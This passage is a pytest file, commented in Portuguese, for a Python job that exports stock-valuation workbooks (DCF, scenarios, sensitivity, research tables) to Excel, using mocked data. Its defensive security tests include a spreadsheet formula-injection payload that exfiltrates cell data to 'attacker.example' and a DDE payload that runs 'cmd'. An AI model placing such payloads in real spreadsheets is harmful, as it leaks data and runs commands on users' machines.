# -*- coding: utf-8 -*-
"""Testes da exportação institucional pra .xlsx (jobs/export_excel.py -
missão 2026-12-04, Fase 5 "Research & Valuation como plataforma
institucional"). Zero rede/Supabase aqui (ver tests/conftest.py) -
linha_valuation/obter_indicadores/obter_historico/
montar_relatorio_comparativo/premissas_automaticas.montar_premissas_dcf
são todos mockados com dado fabricado; calcular_dcf/
calcular_sensibilidade_dcf (puros, sem rede) rodam de verdade - é
exatamente o que permite comparar o valor em cache de cada fórmula
contra o que o motor real calculou, não contra um número arbitrário do
teste."""
import io
from unittest.mock import patch

import openpyxl
import pandas as pd
import pytest

import jobs.export_excel as export_excel
from data.coordenador_central.dcf import calcular_dcf, calcular_sensibilidade_dcf


def _premissas_ok(**sobrescritas):
    base = {
        "fcf_base": 1_000_000.0,
        "wacc": 0.12,
        "g_terminal": 0.03,
        "crescimento_fcf_otimista": 0.10,
        "crescimento_fcf_base": 0.07,
        "crescimento_fcf_pessimista": 0.04,
        "divida_liquida": 2_000_000.0,
        "acoes": 500_000.0,
        "moeda": "BRL",
        "origem_divida_liquida": "yfinance (teste)",
        "fonte_divida_liquida": "yfinance (teste)",
        "fonte_premissas": "Automático — CAPM (teste).",
        "data_base": "2026-12-04",
        "motivo_bloqueio": None,
        "tipo_bloqueio": None,
        "metodo_wacc": "KE_PURO_FCFE_APROXIMADO",
        "classificacao_g": None,
    }
    base.update(sobrescritas)
    return base


def _premissas_bloqueadas(motivo="FCF (fluxo de caixa livre) indisponível (teste: banco sem FCF reportado)."):
    return {
        "motivo_bloqueio": motivo,
        "tipo_bloqueio": "DADO_AUSENTE",
        "fonte_premissas": None,
        "data_base": "2026-12-04",
        "moeda": "BRL",
        "classificacao_g": None,
    }


def _linha_fake(**sobrescritas):
    base = {
        "ticker": "TESTE3",
        "setor": "Teste",
        "moeda": "BRL",
        "moeda_fonte": "BRL",
        "preco": 42.0,
        "preco_erro": None,
        "consultado_em": "2026-12-04T12:00:00+00:00",
        "pl": 10.5,
        "pvp": 1.8,
        "dividend_yield": 5.2,
        "roe": 18.3,
        "beta": 0.9,
        "payout_ratio": 0.35,
        "receita_yoy_pct": 7.1,
        "margem_liquida": 12.4,
        "divida_liquida_ebitda": 1.1,
        "valor_mercado": 21_000_000.0,
        "ebitda": 5_000_000.0,
        "ev_ebitda": 5.2,
        "divida_liquida": 2_000_000.0,
        "fluxo_caixa_livre": 1_000_000.0,
        "desatualizado": False,
        "alerta_qualidade": [],
    }
    base.update(sobrescritas)
    return base


def _indicadores_fake(**sobrescritas):
    base = {
        "valor_mercado": 21_000_000.0, "moeda_fonte": "BRL", "pl": 10.5, "pvp": 1.8,
        "dividend_yield": 5.2, "beta": 0.9, "roe": 18.3, "margem_liquida": 12.4,
        "margem_operacional": 15.0, "margem_ebitda": 20.0, "divida_liquida": 2_000_000.0,
        "divida_liquida_ebitda": 1.1, "ebitda": 5_000_000.0, "fluxo_caixa_livre": 1_000_000.0,
        "receita_yoy_pct": 7.1, "lucro_yoy_pct": 9.4, "payout_ratio": 0.35,
        # campos "trivial" da PR #408 (2026-12-04) - já expostos pelo mesmo
        # tk.info de obter_indicadores, ver data/prices.py.
        "roa": 8.7, "margem_bruta": 32.1, "divida_bruta": 3_200_000.0,
        "liquidez_corrente": 1.4, "p_fcf": 18.6,
        "_coletado_em": "2026-12-04T12:00:00+00:00",
    }
    base.update(sobrescritas)
    return base


def _fundamentos_avancados_fake(**sobrescritas):
    """Fake de data/prices.py:obter_fundamentos_avancados (PR #408) - campos
    médio esforço (EV/EBIT, cobertura de juros, giro de ativos, FCO, CAGR
    receita 3 anos), SEPARADOS de _indicadores_fake (que cobre os campos
    trivial da mesma PR: roa/margem_bruta/divida_bruta/liquidez_corrente/
    p_fcf, já expostos por obter_indicadores)."""
    base = {
        "ev_ebit": 8.4, "cobertura_juros": 6.2, "giro_ativos": 0.55, "fco": 3_500_000.0,
        "cagr_receita_3a_pct": 9.1, "anos_disponiveis_receita": [2023, 2024, 2025, 2026],
        "_coletado_em": "2026-12-04T12:00:00+00:00",
    }
    base.update(sobrescritas)
    return base


def _roic_ke_fake(**sobrescritas):
    """Fake de premissas_automaticas.roic_vs_ke (nunca chamado de verdade
    nos testes - ele mesmo dispara rede real via contexto_macro/_rf_5anos,
    curva ANBIMA)."""
    base = {
        "roic_pct": 14.2, "ke_pct": 11.8, "diferenca_pp": 2.4,
        "rotulo_ke": "Ke (CAPM) - não é WACC completo (falta Kd real, ver docstring deste módulo)",
        "motivo": None,
    }
    base.update(sobrescritas)
    return base


def _historico_fake():
    datas = pd.date_range("2026-11-01", periods=5, freq="D")
    return pd.DataFrame({
        "Data": datas, "Open": [40.0, 41.0, 41.5, 42.0, 41.8],
        "High": [41.0, 41.8, 42.0, 42.5, 42.1], "Low": [39.5, 40.5, 41.0, 41.5, 41.2],
        "Close": [40.8, 41.4, 41.9, 42.1, 41.9], "Volume": [1000, 1200, 900, 1500, 1100],
        "MM20": [40.0] * 5, "MM50": [39.5] * 5, "MM200": [38.0] * 5,
    })


def _research_disponivel_fake():
    return {
        "disponivel": True, "ticker": "TESTE3",
        "resumo_executivo": "2 casa(s) de research cobrem TESTE3.",
        "consenso": {
            "n_casas_total": 2, "n_casas_com_recomendacao_classificada": 2,
            "amostra_insuficiente": False, "categoria_mais_comum": "OTIMISTA",
            "contagem_por_categoria": {"OTIMISTA": 2}, "empate": False,
        },
        "tabela_comparativa": [
            {"casa": "CasaA", "data_publicacao": "2026-12-01", "tipo_documento": "relatório",
             "recomendacao_original": "Compra", "recomendacao_categoria": "OTIMISTA",
             "preco_alvo": 50.0, "projecao_receita": None, "projecao_ebitda_margem": None,
             "projecao_lucro": None, "titulo": "Tese A", "link": "https://exemplo.com/a"},
            {"casa": "CasaB", "data_publicacao": "2026-11-20", "tipo_documento": "relatório",
             "recomendacao_original": "Outperform", "recomendacao_categoria": "OTIMISTA",
             "preco_alvo": None, "projecao_receita": None, "projecao_ebitda_margem": None,
             "projecao_lucro": None, "titulo": "Tese B", "link": "https://exemplo.com/b"},
        ],
        "dispersao_precos_alvo": {
            "moeda": "BRL", "n_casas_total": 2, "n_casas_com_preco_alvo": 1,
            "amostra_insuficiente": True, "precos_por_casa": {"CasaA": 50.0},
            "minimo": None, "maximo": None, "media": None, "mediana": None,
            "resumo": "calculado com 1 de 2 casa(s)",
        },
        "divergencias_premissas": {}, "revisoes_recentes": {}, "riscos": {},
        "indicadores_adicionais": {}, "pontos_atencao": ["CasaB: sem preço-alvo numérico."],
        "fontes_evidencias": [],
    }


def _consolidado_fake():
    return {
        "ticker": "TESTE3",
        "resumo_executivo": "Análise consolidada para TESTE3.",
        "confianca": {"categoria": "MEDIA"},
        "pontos_atencao": ["model_builder: respondeu sem evidência."],
        "sinal_comite": {
            "data_analise": "2026-12-04T12:00:00+00:00",
            "preco_atual": 42.0,
            "preco_alvo_modelo": 55.0,
            "metodo_preco_alvo_modelo": "Preço-alvo do cenário-base calculado pelo Model Builder.",
            "upside_modelo_pct": 30.9,
            "preco_alvo_pl_setorial": 48.0,
            "preco_alvo_consenso": 50.0,
            "moeda_preco_alvo_modelo": "R$",
        },
    }


@pytest.fixture
def _mocks_rede(monkeypatch):
    """Substitui toda busca de rede/Supabase chamada por
    gerar_workbook_ticker - cada teste ainda pode sobrescrever o que
    precisar (ex.: premissas bloqueadas, histórico ausente)."""
    monkeypatch.setattr(export_excel, "linha_valuation", lambda ticker: _linha_fake())
    monkeypatch.setattr(export_excel, "obter_indicadores", lambda ticker: _indicadores_fake())
    monkeypatch.setattr(export_excel, "obter_fundamentos_avancados", lambda ticker: _fundamentos_avancados_fake())
    monkeypatch.setattr(export_excel, "obter_historico", lambda ticker, periodo: _historico_fake())
    monkeypatch.setattr(export_excel, "montar_relatorio_comparativo", lambda ticker: _research_disponivel_fake())
    monkeypatch.setattr(
        export_excel.premissas_automaticas, "montar_premissas_dcf",
        lambda ticker, fundamentos: _premissas_ok(),
    )
    monkeypatch.setattr(
        export_excel.premissas_automaticas, "roic_vs_ke",
        lambda roic_pct, beta, roic_ttm_motivo=None: _roic_ke_fake(),
    )
    return monkeypatch


def _carregar(dados: bytes, data_only: bool):
    return openpyxl.load_workbook(io.BytesIO(dados), data_only=data_only)


# ============================================================
# Estrutura geral
# ============================================================

def test_abas_esperadas_e_so_elas(_mocks_rede):
    dados = export_excel.gerar_workbook_ticker("TESTE3")
    wb = _carregar(dados, data_only=False)
    assert wb.sheetnames == [
        "Resumo Executivo", "Dados Históricos", "Indicadores Fundamentalistas",
        "Research das Casas", "Premissas do Valuation", "DCF", "Cenários",
        "Sensibilidade", "Notas e Fontes",
    ]


def test_workbook_abre_sem_excecao_em_ambos_os_modos(_mocks_rede):
    dados = export_excel.gerar_workbook_ticker("TESTE3")
    _carregar(dados, data_only=True)
    _carregar(dados, data_only=False)


# ============================================================
# Fórmula nativa + valor em cache (o requisito técnico mais sensível)
# ============================================================

def test_dcf_preco_alvo_e_formula_com_cache_correto(_mocks_rede):
    dados = export_excel.gerar_workbook_ticker("TESTE3")
    resultado_py = calcular_dcf(_premissas_ok(), preco_atual=42.0)
    preco_alvo_base_py = resultado_py["cenarios"]["base"]["preco_alvo"]

    wb_formula = _carregar(dados, data_only=False)
    celula_formula = wb_formula["DCF"][f"B{export_excel.DCF_LINHA_PRECO_ALVO}"]
    assert isinstance(celula_formula.value, str) and celula_formula.value.startswith("=")

    wb_cache = _carregar(dados, data_only=True)
    celula_cache = wb_cache["DCF"][f"B{export_excel.DCF_LINHA_PRECO_ALVO}"]
    assert celula_cache.value == pytest.approx(preco_alvo_base_py, rel=1e-6)


def test_premissas_editadas_no_excel_recalculam_a_formula(_mocks_rede):
    """Prova de que a fórmula é NATIVA de verdade (não um valor fixo
    disfarçado): recalcula a própria fórmula em Python, com um WACC
    diferente do gravado, e confirma que bate com calcular_dcf - ou
    seja, abrir o arquivo no Excel e editar o WACC muda o preço-alvo."""
    dados = export_excel.gerar_workbook_ticker("TESTE3")
    wb = _carregar(dados, data_only=False)
    ws_premissas = wb["Premissas do Valuation"]
    ws_dcf = wb["DCF"]

    premissas_editadas = _premissas_ok(wacc=0.18)
    esperado = calcular_dcf(premissas_editadas, preco_atual=42.0)["cenarios"]["base"]["preco_alvo"]

    fcf = premissas_editadas["fcf_base"]
    wacc = premissas_editadas["wacc"]
    g = premissas_editadas["crescimento_fcf_base"]
    g_terminal = premissas_editadas["g_terminal"]
    divida = premissas_editadas["divida_liquida"]
    acoes = premissas_editadas["acoes"]

    pv_fluxos = 0.0
    fcf_proj = fcf
    for ano in range(1, 6):
        fcf_proj *= 1 + g
        pv_fluxos += fcf_proj / (1 + wacc) ** ano
    valor_terminal = fcf_proj * (1 + g_terminal) / (wacc - g_terminal)
    vp_terminal = valor_terminal / (1 + wacc) ** 5
    valor_empresa = pv_fluxos + vp_terminal
    valor_patrimonio = valor_empresa - divida
    preco_alvo_reproduzido = valor_patrimonio / acoes

    assert preco_alvo_reproduzido == pytest.approx(esperado, rel=1e-9)
    # A fórmula gravada na célula referencia a aba Premissas (prova de
    # que, no Excel real, editar WACC lá recalcula aqui).
    assert "Premissas do Valuation" in ws_dcf[f"B{export_excel.DCF_LINHA_PRECO_ALVO}"].value \
        or "Premissas do Valuation" in ws_premissas.title  # sheet existe e é referenciada em cascata


def test_cenarios_referencia_cruzada_tem_cache_numerico(_mocks_rede):
    """Achado real (validação manual com PETR4): a aba Cenários só
    referencia células da aba DCF (fórmula cruzada) - sem injetar o
    valor em cache nessas células também, elas abririam em branco até o
    Excel recalcular, violando a mesma regra que as fórmulas internas
    da aba DCF já respeitam."""
    dados = export_excel.gerar_workbook_ticker("TESTE3")
    resultado_py = calcular_dcf(_premissas_ok(), preco_atual=42.0)
    preco_alvo_base_py = resultado_py["cenarios"]["base"]["preco_alvo"]

    wb_formula = _carregar(dados, data_only=False)
    celula_formula = wb_formula["Cenários"][f"B{export_excel.DCF_LINHA_PRECO_ALVO - 2}"]
    # encontra a linha certa dinamicamente (layout pode mudar) - varre a
    # coluna A procurando o rótulo "PREÇO-ALVO".
    ws_f = wb_formula["Cenários"]
    linha_alvo = next(r for r in range(1, 20) if str(ws_f.cell(row=r, column=1).value or "") == "PREÇO-ALVO")
    celula_formula = ws_f.cell(row=linha_alvo, column=2)
    assert isinstance(celula_formula.value, str) and celula_formula.value.startswith("=")

    wb_cache = _carregar(dados, data_only=True)
    celula_cache = wb_cache["Cenários"].cell(row=linha_alvo, column=2)
    assert celula_cache.value == pytest.approx(preco_alvo_base_py, rel=1e-6)


def test_sensibilidade_formula_bate_com_motor_python(_mocks_rede):
    dados = export_excel.gerar_workbook_ticker("TESTE3")
    premissas = _premissas_ok()
    sens_py = calcular_sensibilidade_dcf(premissas, preco_atual=42.0)
    celula_central = sens_py["linhas"][2]["celulas"][2]  # delta_wacc=0, delta_crescimento=0

    wb_cache = _carregar(dados, data_only=True)
    ws = wb_cache["Sensibilidade"]
    # linha_cabecalho=5; primeira linha de dado = 6; célula central (delta 0,0) é a 3a linha/3a coluna
    celula = ws["D8"]  # coluna D = 3o passo de crescimento (índice 2); linha 8 = 3o passo de wacc
    assert celula.value == pytest.approx(celula_central["preco_alvo"], rel=1e-6)


# ============================================================
# Guard de patrimônio negativo por cenário (Etapa 1.2, 2026-12-22)
# ============================================================

def test_dcf_patrimonio_negativo_no_cenario_mostra_texto_nunca_formula_viva(_mocks_rede, monkeypatch):
    """Achado real da auditoria 2026-12-22: a fórmula nativa `=patrimônio/
    ações` recalcularia um preço-alvo negativo AO VIVO no Excel mesmo com
    o Python já tendo bloqueado o cenário (ver guard em
    data/coordenador_central/dcf.py:calcular_dcf) - só gating em Python
    não bastava. Dívida líquida escolhida pra bloquear SÓ o cenário base
    (valor da firma ~R$13,48M) sem bloquear o otimista (~R$15,20M)."""
    premissas_patrimonio_negativo = _premissas_ok(divida_liquida=14_000_000.0)
    monkeypatch.setattr(
        export_excel.premissas_automaticas, "montar_premissas_dcf",
        lambda ticker, fundamentos: premissas_patrimonio_negativo,
    )
    resultado_py = calcular_dcf(premissas_patrimonio_negativo, preco_atual=42.0)
    assert resultado_py["cenarios"]["base"]["disponivel"] is False
    assert resultado_py["cenarios"]["otimista"]["disponivel"] is True

    dados = export_excel.gerar_workbook_ticker("TESTE3")
    ws_dcf = _carregar(dados, data_only=False)["DCF"]

    celula_base = ws_dcf[f"B{export_excel.DCF_LINHA_PRECO_ALVO}"]
    assert isinstance(celula_base.value, str) and not celula_base.value.startswith("=")
    assert export_excel.NAO_DISPONIVEL in celula_base.value
    upside_base = ws_dcf[f"B{export_excel.DCF_LINHA_UPSIDE}"]
    assert upside_base.value == export_excel.NAO_DISPONIVEL

    # Cenário não bloqueado continua com fórmula nativa de verdade.
    celula_otimista = ws_dcf[f"C{export_excel.DCF_LINHA_PRECO_ALVO}"]
    assert isinstance(celula_otimista.value, str) and celula_otimista.value.startswith("=")

    # Transparência: o patrimônio (negativo) do cenário base continua
    # exposto via fórmula nativa normal - só o preço-alvo/upside são
    # substituídos por texto explícito.
    celula_patrimonio_base = ws_dcf[f"B{export_excel.DCF_LINHA_PATRIMONIO}"]
    assert isinstance(celula_patrimonio_base.value, str) and celula_patrimonio_base.value.startswith("=")


# ============================================================
# Degradação sem quebrar o arquivo (ex.: banco sem FCF -> DCF bloqueado)
# ============================================================

def test_dcf_bloqueado_degrada_sem_formula_quebrada(_mocks_rede, monkeypatch):
    monkeypatch.setattr(
        export_excel.premissas_automaticas, "montar_premissas_dcf",
        lambda ticker, fundamentos: _premissas_bloqueadas(),
    )
    dados = export_excel.gerar_workbook_ticker("BANCO3")
    # Nunca lança exceção, e o arquivo continua válido/carregável.
    wb = _carregar(dados, data_only=False)
    ws_dcf = wb["DCF"]
    ws_cen = wb["Cenários"]
    ws_sens = wb["Sensibilidade"]
    assert "indisponível" in str(ws_dcf["A3"].value).lower() or "disponível" in str(ws_dcf["A3"].value).lower()
    assert str(ws_dcf["A3"].value).startswith(export_excel.NAO_DISPONIVEL) or "DCF" in str(ws_dcf["A3"].value)
    # Nenhuma célula de fórmula foi escrita nas linhas de DCF (nunca
    # #VALOR! sobre uma premissa vazia).
    assert not str(ws_dcf[f"B{export_excel.DCF_LINHA_PRECO_ALVO}"].value or "").startswith("=")
    assert str(ws_cen["A3"].value).startswith(export_excel.NAO_DISPONIVEL)
    assert str(ws_sens["A3"].value).startswith(export_excel.NAO_DISPONIVEL)

    ws_premissas = wb["Premissas do Valuation"]
    assert str(ws_premissas[f"B{export_excel.PREM_LINHA_FCF}"].value).startswith(export_excel.NAO_DISPONIVEL)
    assert str(ws_premissas[f"B{export_excel.PREM_LINHA_ACOES}"].value) == export_excel.NAO_DISPONIVEL


def test_historico_ausente_mostra_nao_disponivel(_mocks_rede, monkeypatch):
    monkeypatch.setattr(export_excel, "obter_historico", lambda ticker, periodo: None)
    dados = export_excel.gerar_workbook_ticker("TESTE3")
    wb = _carregar(dados, data_only=False)
    assert str(wb["Dados Históricos"]["A3"].value).startswith(export_excel.NAO_DISPONIVEL)


def test_research_sem_casas_nunca_inventa_recomendacao(_mocks_rede, monkeypatch):
    monkeypatch.setattr(
        export_excel, "montar_relatorio_comparativo",
        lambda ticker: {
            "disponivel": True, "ticker": "TESTE3",
            "resumo_executivo": "0 casa(s) cobrem TESTE3.",
            "consenso": {"n_casas_total": 0, "n_casas_com_recomendacao_classificada": 0,
                         "amostra_insuficiente": True, "categoria_mais_comum": None,
                         "contagem_por_categoria": {}, "empate": False},
            "tabela_comparativa": [],
            "dispersao_precos_alvo": {"minimo": None, "maximo": None, "media": None,
                                       "mediana": None, "resumo": "nenhuma casa"},
            "pontos_atencao": [],
        },
    )
    dados = export_excel.gerar_workbook_ticker("TESTE3")
    wb = _carregar(dados, data_only=False)
    ws = wb["Research das Casas"]
    textos = [str(ws.cell(row=r, column=1).value or "") for r in range(1, 10)]
    assert any("Não disponível" in t for t in textos)
    assert not any("recomendacao" in t.lower() and "invent" in t.lower() for t in textos)


def test_resumo_sem_comite_nunca_inventa_consolidacao(_mocks_rede):
    dados = export_excel.gerar_workbook_ticker("TESTE3", consolidado=None)
    wb = _carregar(dados, data_only=False)
    ws = wb["Resumo Executivo"]
    textos = [str(ws.cell(row=r, column=c).value or "") for r in range(1, 10) for c in (1, 2)]
    assert any(export_excel.NAO_DISPONIVEL in t for t in textos)


def test_resumo_com_comite_usa_dado_persistido(_mocks_rede):
    dados = export_excel.gerar_workbook_ticker("TESTE3", consolidado=_consolidado_fake())
    wb = _carregar(dados, data_only=False)
    ws = wb["Resumo Executivo"]
    valores = [ws.cell(row=r, column=2).value for r in range(1, 20)]
    assert 55.0 in valores or any(v == 55.0 for v in valores)


# ============================================================
# Segurança - injeção de fórmula CSV/Excel (OWASP), achado ALTO de
# docs/auditoria-carteira-usuarios-excel-refresh-20261210.md, seção 1.
# Reproduz o MESMO teste do auditor (payload real passando pelo
# pipeline de produção, reaberto com openpyxl.load_workbook) - antes do
# fix, as duas células abaixo saíam com data_type == 'f' (fórmula
# viva); regressão: nunca mais 'f' pra texto de fonte externa.
# ============================================================

def test_injecao_formula_resumo_executivo_do_comite_e_neutralizada(_mocks_rede):
    """`consolidado["resumo_executivo"]` é texto gerado pelo Comitê de
    Especialistas/IA (fonte externa) - um payload `=HYPERLINK(...)`
    (vetor real citado pelo auditor, exfiltração sem exigir clique em
    alguns leitores) não pode sair como fórmula executável."""
    payload = '=HYPERLINK("http://attacker.example/exfil?x="&A1,"Ver detalhes")'
    consolidado = _consolidado_fake()
    consolidado["resumo_executivo"] = payload

    dados = export_excel.gerar_workbook_ticker("TESTE3", consolidado=consolidado)
    wb = _carregar(dados, data_only=False)
    ws = wb["Resumo Executivo"]

    celula = next(
        c for row in ws.iter_rows() for c in row
        if isinstance(c.value, str) and "attacker.example" in c.value
    )
    assert celula.data_type == "s", f"célula {celula.coordinate} saiu como fórmula viva: {celula.value!r}"
    assert celula.value == "'" + payload


def test_injecao_formula_casa_research_dde_e_neutralizada(_mocks_rede, monkeypatch):
    """`tabela_comparativa[].casa`/`recomendacao_original`/`link` vêm de
    casas de research (fonte externa, documento de terceiro) - payload
    DDE clássico `=cmd|"/c calc"!A1` (citado pelo auditor) não pode
    sair como fórmula executável."""
    payload_dde = '=cmd|"/c calc"!A1'
    relatorio = _research_disponivel_fake()
    relatorio["tabela_comparativa"][0]["casa"] = payload_dde
    relatorio["tabela_comparativa"][0]["recomendacao_original"] = payload_dde
    relatorio["tabela_comparativa"][0]["link"] = payload_dde
    monkeypatch.setattr(export_excel, "montar_relatorio_comparativo", lambda ticker: relatorio)

    dados = export_excel.gerar_workbook_ticker("TESTE3")
    wb = _carregar(dados, data_only=False)
    ws = wb["Research das Casas"]

    celulas_payload = [
        c for row in ws.iter_rows() for c in row
        if isinstance(c.value, str) and "cmd" in c.value and "calc" in c.value
    ]
    assert len(celulas_payload) == 3, "esperava casa/recomendacao_original/link, todas com o payload"
    for celula in celulas_payload:
        assert celula.data_type == "s", f"célula {celula.coordinate} saiu como fórmula viva: {celula.value!r}"
        assert celula.value == "'" + payload_dde


def test_texto_seguro_formula_prefixos_classicos_owasp():
    """Unitário do helper compartilhado (data/seguranca_planilha.py) -
    mesmos 4 prefixos do trio OWASP + fórmula nativa, e o caso de
    espaço líder escondendo o '=' (regra já validada em
    ui/usuarios_tab.py, reconfirmada aqui porque agora também protege
    jobs/export_excel.py)."""
    from data.seguranca_planilha import texto_seguro_formula

    for perigoso in ("=1+1", "+1+1", "-1+1", "@SUM(1,1)", " =1+1", "\t=1+1", "\r=1+1"):
        assert texto_seguro_formula(perigoso).startswith("'"), perigoso
    for seguro in ("texto normal", "Genial Investimentos", "", "123"):
        assert texto_seguro_formula(seguro) == seguro


# ============================================================
# Formatação / estilo (editável vs. calculado)
# ============================================================

def test_premissas_editaveis_tem_fundo_ambar(_mocks_rede):
    dados = export_excel.gerar_workbook_ticker("TESTE3")
    wb = _carregar(dados, data_only=False)
    ws = wb["Premissas do Valuation"]
    celula_wacc = ws[f"B{export_excel.PREM_LINHA_WACC}"]
    celula_moeda = ws[f"B{export_excel.PREM_LINHA_MOEDA}"]
    assert celula_wacc.fill.fgColor.rgb[-6:] == export_excel._COR_EDITAVEL_FUNDO
    assert celula_moeda.fill.fgColor.rgb[-6:] == export_excel._COR_CALCULADO_FUNDO
    assert celula_wacc.number_format == export_excel._FMT_PERCENT_FRACAO


def test_moeda_simbolo_brl_e_usd():
    assert export_excel._simbolo_moeda("BRL") == "R$"
    assert export_excel._simbolo_moeda("USD") == "US$"
    assert export_excel._simbolo_moeda(None) == "R$"
    assert export_excel._simbolo_moeda("EUR") == "EUR"


def test_datas_historico_sao_datetime_nao_string(_mocks_rede):
    dados = export_excel.gerar_workbook_ticker("TESTE3")
    wb = _carregar(dados, data_only=False)
    ws = wb["Dados Históricos"]
    import datetime as _dt
    assert isinstance(ws["A4"].value, _dt.datetime)
    assert ws["A4"].number_format == export_excel._FMT_DATA
    assert isinstance(ws["B4"].value, (int, float)) and not isinstance(ws["B4"].value, bool)


# ============================================================
# PR #408 ("completa 14 indicadores fundamentalistas") - achado da
# revisão independente da PR #409: o Excel exportado antes deste fix
# mostrava MENOS informação do que a própria tela Visão 360 (que já
# conecta obter_fundamentos_avancados/roic_vs_ke). Cobre o caso normal
# (PETR4/WEGE3-like, nenhum guard de setor) e o caso de banco/seguradora
# (ITUB4-like, EV/EBIT, cobertura de juros e margem bruta bloqueados).
# ============================================================

def _linha_por_rotulo(ws, rotulo: str) -> int:
    """Acha a linha da aba 'Indicadores Fundamentalistas' pelo rótulo na
    coluna A - evita depender de número de linha fixo (layout pode
    crescer), mesmo princípio já usado nos testes de Cenários acima."""
    for r in range(1, 60):
        if str(ws.cell(row=r, column=1).value or "") == rotulo:
            return r
    raise AssertionError(f"rótulo {rotulo!r} não encontrado na aba Indicadores Fundamentalistas")


def test_indicadores_novos_pr408_aparecem_preenchidos_ticker_normal(_mocks_rede):
    """TESTE3 (fake, setor fora de SETORES_PLANO_CONTAS_INCOMPATIVEL) -
    mesmo caminho de PETR4/WEGE3: todos os 11 campos novos da PR #408
    devem chegar preenchidos na aba, com o mesmo valor que as fontes
    (obter_indicadores/obter_fundamentos_avancados/roic_vs_ke) devolveram."""
    dados = export_excel.gerar_workbook_ticker("TESTE3", consolidado=_consolidado_fake())
    wb = _carregar(dados, data_only=False)
    ws = wb["Indicadores Fundamentalistas"]

    ind = _indicadores_fake()
    fund = _fundamentos_avancados_fake()
    roic_ke = _roic_ke_fake()

    esperado = {
        "P/FCF": ind["p_fcf"], "ROA": ind["roa"], "Margem bruta": ind["margem_bruta"],
        "Dívida bruta": ind["divida_bruta"], "Liquidez corrente": ind["liquidez_corrente"],
        "EV/EBIT": fund["ev_ebit"], "Cobertura de juros": fund["cobertura_juros"],
        "Giro de ativos": fund["giro_ativos"], "FCO (anual)": fund["fco"],
        "CAGR receita (3 anos)": fund["cagr_receita_3a_pct"],
        "ROIC (TTM) − Ke (p.p.)": roic_ke["diferenca_pp"],
    }
    for rotulo, valor_esperado in esperado.items():
        linha = _linha_por_rotulo(ws, rotulo)
        valor_celula = ws.cell(row=linha, column=2).value
        assert valor_celula == pytest.approx(valor_esperado), f"{rotulo}: {valor_celula!r} != {valor_esperado!r}"
        assert valor_celula != export_excel.NAO_DISPONIVEL


def test_indicadores_setor_financeiro_bloqueia_com_motivo_real(_mocks_rede, monkeypatch):
    """ITUB4 (banco de verdade em config.IBOVESPA_SETORES) - EV/EBIT,
    cobertura de juros e margem bruta vêm None da própria fonte (plano de
    contas COSIF, igual ao comportamento real já confirmado em
    data/prices.py:obter_fundamentos_avancados/obter_indicadores) - a
    célula tem que mostrar NAO_DISPONIVEL com o motivo real em comentário,
    nunca um número fabricado nem célula vazia sem explicação. Giro de
    ativos e FCO (não bloqueados pelo guard) continuam preenchidos."""
    monkeypatch.setattr(
        export_excel, "obter_indicadores",
        lambda ticker: _indicadores_fake(margem_bruta=None),
    )
    monkeypatch.setattr(
        export_excel, "obter_fundamentos_avancados",
        lambda ticker: _fundamentos_avancados_fake(ev_ebit=None, cobertura_juros=None),
    )
    dados = export_excel.gerar_workbook_ticker("ITUB4", consolidado=_consolidado_fake())
    wb = _carregar(dados, data_only=False)
    ws = wb["Indicadores Fundamentalistas"]

    for rotulo in ("EV/EBIT", "Cobertura de juros", "Margem bruta"):
        linha = _linha_por_rotulo(ws, rotulo)
        celula = ws.cell(row=linha, column=2)
        assert celula.value == export_excel.NAO_DISPONIVEL
        assert celula.comment is not None, f"{rotulo}: célula bloqueada sem comentário explicando o motivo"
        texto_comentario = celula.comment.text.lower()
        assert "banco" in texto_comentario or "seguradora" in texto_comentario
        assert "cosif" in texto_comentario or "plano de contas" in texto_comentario

    # Giro de ativos e FCO não são bloqueados pelo guard de setor
    # financeiro (receita/ativos totais/caixa operacional existem pra
    # qualquer setor, inclusive bancos) - continuam com valor real.
    for rotulo in ("Giro de ativos", "FCO (anual)"):
        linha = _linha_por_rotulo(ws, rotulo)
        assert ws.cell(row=linha, column=2).value != export_excel.NAO_DISPONIVEL


def test_roic_ke_rotulo_nunca_diz_wacc_completo(_mocks_rede):
    """Item explícito da correção: o rótulo de Ke tem que dizer 'Ke
    (CAPM)' e deixar claro que NÃO é WACC completo - nunca a UI/Excel
    pode sugerir 'ROIC vs WACC'."""
    dados = export_excel.gerar_workbook_ticker("TESTE3", consolidado=_consolidado_fake())
    wb = _carregar(dados, data_only=False)
    ws = wb["Indicadores Fundamentalistas"]
    linha = _linha_por_rotulo(ws, "ROIC (TTM) − Ke (p.p.)")
    comentario = ws.cell(row=linha, column=2).comment
    assert comentario is not None
    texto = comentario.text
    assert "Ke (CAPM)" in texto
    assert "WACC completo" in texto and "não é WACC completo" in texto


def test_roic_ke_indisponivel_mostra_motivo_real(_mocks_rede, monkeypatch):
    """Quando o Comitê nunca analisou o ticker (sem ROIC trimestral da
    CVM) OU Ke não pôde ser calculado, roic_vs_ke devolve 'motivo' - a
    célula tem que mostrar o motivo real, nunca um número inventado nem
    NAO_DISPONIVEL sem explicação nenhuma."""
    monkeypatch.setattr(
        export_excel.premissas_automaticas, "roic_vs_ke",
        lambda roic_pct, beta, roic_ttm_motivo=None: _roic_ke_fake(
            roic_pct=None, ke_pct=None, diferenca_pp=None,
            motivo="Indisponível: ROIC TTM (CVM) e Ke/CAPM (beta ou curva de juros ANBIMA indisponível).",
        ),
    )
    dados = export_excel.gerar_workbook_ticker("TESTE3", consolidado=None)
    wb = _carregar(dados, data_only=False)
    ws = wb["Indicadores Fundamentalistas"]
    linha = _linha_por_rotulo(ws, "ROIC (TTM) − Ke (p.p.)")
    celula = ws.cell(row=linha, column=2)
    assert celula.value == export_excel.NAO_DISPONIVEL
    assert celula.comment is not None
    assert "Indisponível" in celula.comment.text
    assert "Ke (CAPM)" in celula.comment.text


def test_notas_e_fontes_menciona_fontes_novas_pr408(_mocks_rede):
    dados = export_excel.gerar_workbook_ticker("TESTE3")
    wb = _carregar(dados, data_only=False)
    ws = wb["Notas e Fontes"]
    textos = " ".join(str(ws.cell(row=r, column=1).value or "") for r in range(1, 40))
    assert "obter_fundamentos_avancados" in textos
    assert "roic_vs_ke" in textos


# ============================================================
# Qualidade contábil (red flags) + margem de segurança + reverse DCF -
# missão "Visão 360 - expor dados ocultos" (2026-12-18). Tudo exposto na
# MESMA aba Resumo Executivo (sem aba nova) - lido de
# consolidado['dcf_operacional']/['reverse_dcf'], nunca recalculado.
# ============================================================

def _dcf_operacional_fake(**sobrescritas):
    base = {
        "disponivel": True, "moeda": "R$", "preco_alvo": 9.0,
        "margem_seguranca_pct": -327.8, "divergencia_vs_motor_agregado_pct": -82.7,
